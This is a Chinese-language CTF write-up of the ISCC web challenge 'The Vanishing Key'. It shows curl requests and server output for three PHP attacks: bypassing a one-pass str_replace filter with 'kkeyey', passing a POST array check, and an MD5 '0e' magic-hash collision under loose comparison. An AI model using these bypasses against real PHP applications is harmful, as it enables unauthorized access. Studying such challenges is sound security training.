---
title: "消失的密钥 (The Vanishing Key)"
ctf: "ISCC"
date: 2026-05-01
category: web
flag_format: "ISCC{...}"
---

# 消失的密钥 (The Vanishing Key)

## 题目概述

题目给出一个 Web 服务：

```text
http://39.105.213.28:12601/
```

题面提示防护系统对 `Key` 这个词异常敏感。实际考点是 PHP 字符串过滤绕过、数组参数结构校验，以及 PHP 弱类型哈希碰撞。

## 初始分析

访问首页后可以看到一个 GET 表单：

```html
<form method='GET'>
  <input type='text' name='step1'>
  <input type='submit' value='Login'>
</form>
```

输入 `step1=key` 时，回显的 `Resultant String` 为空；输入 `step1=Key` 时则原样回显 `Key`。这说明后端很可能做了类似下面的一次性过滤：

```php
$input = str_replace('key', '', $_GET['step1']);
```

如果后续要求过滤后的结果等于 `key`，可以使用重叠字符串绕过。

## 解题步骤

### 1. 第一阶段：绕过 key 过滤

构造：

```text
kkeyey
```

如果后端执行一次 `str_replace('key', '', 'kkeyey')`，中间的 `key` 被删除后，剩余字符会重新拼成 `key`。

验证请求：

```bash
curl -s 'http://39.105.213.28:12601/?step1=kkeyey'
```

页面返回：

```text
[AUTH] Phase 1 Success. Master Const: 1337
[SYS] Error: POST data structure 'a' missing. Terminal locked.
```

第一阶段通过，并泄露下一阶段常量 `1337`。

### 2. 第二阶段：POST 数组结构

页面提示缺少 POST 数据结构 `a`。尝试普通参数和数组参数后，发现只有下面的结构能够通过：

```text
a[key]=1337
```

验证请求：

```bash
curl -s -X POST 'http://39.105.213.28:12601/?step1=kkeyey' \
  -d 'a[key]=1337'
```

页面返回：

```text
[AUTH] Phase 1 Success. Master Const: 1337
[AUTH] Phase 2 Identity Confirmed. Hash protocol initiated.
[SYS] Collision check pending. Collision pending. (Params 'a', 'b' required via GET. )
```

第二阶段通过，下一阶段要求 GET 参数 `a`、`b` 做哈希碰撞校验。

### 3. 第三阶段：PHP 弱类型哈希碰撞

PHP 中如果使用 `==` 比较两个 MD5 值，形如 `0e...` 的字符串会被当作科学计数法数字 0。常见碰撞对：

```text
QNKCDZO
240610708
```

它们的 MD5 都是 `0e` 开头：

```text
md5("QNKCDZO")   = 0e830400451993494058024219903391
md5("240610708") = 0e462097431906509019562988736854
```

在弱比较下：

```php
md5("QNKCDZO") == md5("240610708")  // true
```

最终请求：

```bash
curl -s -X POST 'http://39.105.213.28:12601/?step1=kkeyey&a=QNKCDZO&b=240610708' \
  -d 'a[key]=1337'
```

服务端返回：

```html
CREDENTIAL_FOUND: <code>ISCC{hash_collision_v1_0e_2x_stable}</code>
```

## 一行命令

```bash
curl -s -X POST 'http://39.105.213.28:12601/?step1=kkeyey&a=QNKCDZO&b=240610708' -d 'a[key]=1337'
```

## Flag / 凭据

靶机页面返回的 `CREDENTIAL_FOUND` 值为：

```text
ISCC{hash_collision_v1_0e_2x_stable}
```

注：如果平台提交该值失败，需要确认比赛平台是否要求提交另一个最终 flag、是否存在环境刷新导致的动态 flag，或是否需要从该 credential 继续兑换真正 flag。

## 总结

本题由三段 PHP 常见问题串联：

1. `str_replace` 一次性过滤可用重叠字符串 `kkeyey` 绕过。
2. PHP 支持 `a[key]=1337` 这种 POST 数组结构，能满足后端对 `$_POST['a']['key']` 的校验。
3. MD5 `0e` 魔术哈希在 PHP 弱比较 `==` 中会被当作数字 0，从而绕过哈希碰撞判断。
